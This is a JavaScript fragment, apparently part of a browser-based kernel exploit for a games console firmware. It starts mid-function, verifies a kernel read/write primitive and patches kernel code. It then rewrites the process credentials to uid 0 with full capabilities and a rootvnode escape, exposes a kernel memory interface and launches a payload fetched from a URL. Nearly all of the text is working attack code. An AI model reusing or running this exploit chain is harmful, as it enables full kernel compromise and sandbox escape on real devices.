    say("    bootstrap did not stick"); return false;
  }

  const m1 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const before = sc(S.mprotect, v(m1.lo, m1.hi), 0x4000, 7).i32;
  sc(S.ioctl, probe, 0xC0000000 + (8 * 0x10000) + (97 * 0x100) + 1, alloc(64).at);
  const m2 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const after = sc(S.mprotect, v(m2.lo, m2.hi), 0x4000, 7).i32;

  const k = openRing0(hostFree);
  const thread = (before !== 0 && after === 0) ? k.thread() : null;
  const gated = thread !== null && inHeap(thread);

  if (!(gated && k.write_v(plus(file, 0x08), ops))) {
    const wOld = alloc(16); pokeAt(wOld, 0, ops);
    shot.take(function (c) { c.put(plus(file, 0x08), wOld.at, 8); });
  }
  sc(S.close, probe);

  if (before === 0 || after !== 0) {
    say("[6] kernel unchanged, rwx " + before + " before and " + after + " after -- "
        + shot.fired + " shots used");
    return false;
  }
  say("[6] kernel patched, rwx is open -- " + shot.fired + " shots used");

  if (!gated) { say("[7] the gate did not answer"); return false; }
  const base2 = k.base();
  if (!base2 || !same(base2, kbase)) {
    say("[7] the gate reports " + (base2 ? text(base2) : "nothing")
        + ", the leak said " + text(kbase));
    return false;
  }
  say("[7] gate is live, thread " + text(thread));

  // ---- kernel dump mode: skip patching, dump .text, return ----
  if (ctx.params && ctx.params.get("mode") === "dump") {
    say("[dump] entering kernel dump mode");
    try {
      const ok = await kernelDump(k, kbase, say);
      if (ok) say("[dump] kernel dump completed successfully");
      else   say("[dump] kernel dump failed — check dump_log.txt");
    } catch (e) {
      say("[dump] exception: " + ((e && e.message) || e));
    }
    return true;  // skip patching/jailbreak, exit attempt cleanly
  }
  // ---- end dump mode ----

  const failOut = function (why) {
    say(why);
    try {
      const p0 = k.read_v(plus(thread, 0x08));
      const f0 = p0 && k.read_v(plus(p0, 0x48));
      const o0 = f0 && k.read_v(f0);
      if (o0 && inHeap(o0)
          && teardown(k, kbase, o0, shot.devs, shot.queues, hostFree))
        say("handles defused after the failure -- this page may close");
      else
        say("the handles are NOT defused -- do not close this page, cold boot instead");
    } catch (e) {
      say("teardown threw: " + ((e && e.message) || e));
    }
    return false;
  };

  {
    const SHIFTS = [0, 16, 768, 864, 880, 992, 1024, 1152, 1200, 1280];
    let adj = 0;
    for (let i = 0; i < PATCHES.length; i++) {
      const off = PATCHES[i][0];
      const nb = unhex(PATCHES[i][1]);
      const cur = k.read(kat(off), nb.length);
      if (cur && sameBytes(cur, nb)) continue;

      const exp = unhex(PATCHES[i][3]);
      const ec = k.read(kat(off), exp.length);
      if (ec && sameBytes(ec, exp)) continue;

      let best = -1;
      for (let s = 1; s < SHIFTS.length; s++) {
        const t = k.read(kat(off + SHIFTS[s]), exp.length);
        if (t && sameBytes(t, exp)) { best = SHIFTS[s]; break; }
      }
      if (best > 0) {
        say("[7b] " + PATCHES[i][2] + " shifted +" + best + " -> 0x" + (off + best).toString(16));
        PATCHES[i][0] = off + best;
        adj++;
      } else {
        say("[7b] " + PATCHES[i][2] + " at 0x" + off.toString(16) + " unresolved");
      }
    }
    if (adj > 0) say("[7b] adjusted " + adj + " patch offsets for this firmware");
  }

  /* Bisect knobs stay: ?agpatches=0 drops the whole table, ?agskip=0,1,2
     drops chosen indices. Default applies all of it. */
  let done = 0, failed = null;
  const agAll = ctx.params && ctx.params.get("agpatches") === "0";
  const agSkipRaw = ctx.params ? ctx.params.get("agskip") : null;
  const skipSet = agAll ? new Set(PATCHES.map(function (p, i) { return i; }))
    : new Set(String(agSkipRaw || "")
        .split(",").filter(function (s) { return s !== ""; }).map(Number));
  const list = PATCHES.filter(function (p, i) { return !skipSet.has(i); });
  if (!list.length) {
    say("[8] patch table skipped entirely -- gate and defuse still run");
  } else {
    if (!k.apply(kbase, list)) { return failOut("[8] the patch pass did not return"); }
    for (let i = 0; i < list.length; i++) {
      const bytes = unhex(list[i][1]);
      const got = k.read(kat(list[i][0]), bytes.length);
      if (got && sameBytes(got, bytes)) done++; else failed = failed || list[i][2];
    }
    say("[8] " + done + " of " + list.length + " kernel patches in place"
        + (skipSet.size ? " -- skipped [" + Array.from(skipSet).join(",") + "]" : "")
        + (failed ? (" -- first missing: " + failed) : ""));
    if (done < list.length) { return failOut("     refusing to go on with a half patched kernel"); }
  }

  const proc = k.read_v(plus(thread, 0x08));
  const fdt = proc && k.read_v(plus(proc, 0x48));
  const ofs = fdt && k.read_v(fdt);
  if (!ofs || !inHeap(ofs)) { return failOut("[9] descriptor table unreadable"); }

  const ucred = proc && k.read_v(plus(proc, 0x40));
  if (!ucred || !inHeap(ucred)) { return failOut("[9] no credentials"); }

  const z4 = new Uint8Array([0, 0, 0, 0]);
  const offs = [0x04, 0x08, 0x0c, 0x14];
  for (let i = 0; i < offs.length; i++) k.write(plus(ucred, offs[i]), z4);
  k.write(plus(ucred, 0x10), new Uint8Array([1, 0, 0, 0]));

  const prison0 = k.read_v(kat(K.prison0));
  if (!prison0 || !inText(prison0)) {
    return failOut(
      "[9] prison0 pointer is " + (prison0 ? text(prison0) : "unreadable")
        + " -- not touching credentials",
    );
  }
  k.write_v(plus(ucred, 0x30), prison0);
  const caps = new Uint8Array(16); caps.fill(0xff);
  k.write(plus(ucred, 0x60), caps);

  const rootvnode = k.read_v(kat(K.rootvnode));
  if (!rootvnode || !inHeap(rootvnode)) { return failOut("[9] rootvnode is not set"); }
  k.write_v(plus(fdt, 0x10), rootvnode);
  k.write_v(plus(fdt, 0x18), rootvnode);

  if (sc(S.getuid).i32 !== 0) { return failOut("[9] still not root"); }
  say("[9] jailbroken, uid 0");

  const iface = {
    base: kbase,
    curproc: proc,
    curproc_fd: fdt,
    curproc_ofiles: ofs,
    thread: thread,
    read: function (at, len) {
      const out = new Uint8Array(len);
      let got = 0;
      while (got < len) {
        const n = Math.min(len - got, STAGE_MAX);
        const s = k.read(plus(at, got), n);
        if (!s) return null;
        out.set(s, got); got += n;
      }
      return out;
    },
    write: function (at, bytes) {
      let done2 = 0;
      while (done2 < bytes.length) {
        const n = Math.min(bytes.length - done2, STAGE_MAX);
        if (!k.write(plus(at, done2), bytes.subarray(done2, done2 + n))) return false;
        done2 += n;
      }
      return true;
    },
    read8: function (at) { return k.read_v(at); },
    write8: function (at, q) { return k.write_v(at, q); },

    data_base: kbase,
  };

  iface.devs = shot.devs;
  iface.queues = shot.queues;
  if (ctx.state) ctx.state.afterglow = iface;

  say("[10] kernel interface is live -- " + shot.devs.length + " handles held open");

  iface.defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree);
  say(iface.defused
      ? "handles defused -- this page may close"
      : "the handles are NOT defused -- do not let this page close");

  if (!iface.defused) {
    say("[p] Handles are not defused; holding the payload launch");
    return false;
  }

  if (ctx.params && ctx.params.get("shnload") === "0") {
    say("[p] payload skipped by shnload=0 -- kernel stays patched, page holds");
    return true;
  }

  // The supplied variant called loadPayload("debug.bin") at this handoff.
  say("[p] Attempting to load " + payloadUrl);
  try {
    iface.payload = await loadPayload(payloadUrl, prefetchedPayload, hostFree);
    iface.payload_file = payloadUrl;
  } catch (error) {
    say("[p] Payload error: " + (error && error.message));
    iface.payload = false;
  }
  if (!iface.payload) {
    say("[p] " + payloadUrl + " did not start");
    return false;
  }

  say("[p] " + payloadUrl + " thread started; startup stages follow in the log");
  say("========================================");
  say("  KERNEL JAILBREAK COMPLETE -- FW 14.02");
  say("  Patches: " + done + "/" + PATCHES.length);
  say("  Payload: " + payloadUrl);
  say("========================================");
  return iface;
}

export async function runAfterglow(ctx, opts) {
  STATE.ctx = ctx;
  const configured = opts && opts.tries != null ? opts.tries
    : ctx.params && ctx.params.get("attempts");
  const requested = Number(configured == null || configured === "" ? AFTERGLOW_ATTEMPTS : configured);
  const max = Number.isInteger(requested) && requested > 0
    ? Math.min(AFTERGLOW_ATTEMPTS, requested) : AFTERGLOW_ATTEMPTS;
  say("[pre] params " + location.search.slice(0, 200));
  try { say("[pre] ua " + String(navigator.userAgent).slice(0, 120)); } catch (e) {}
  for (let n = 1; n <= max; n++) {
    const r = await attempt(ctx, opts);
    if (r) return r;
    if (!STATE.retry) return false;
    if (n === max) { say("gave up after " + n + " attempts"); return false; }
    say("attempt " + n + " fell short -- going again");
    await new Promise(function (ok) { setTimeout(ok, 400); });
  }
  return false;
}
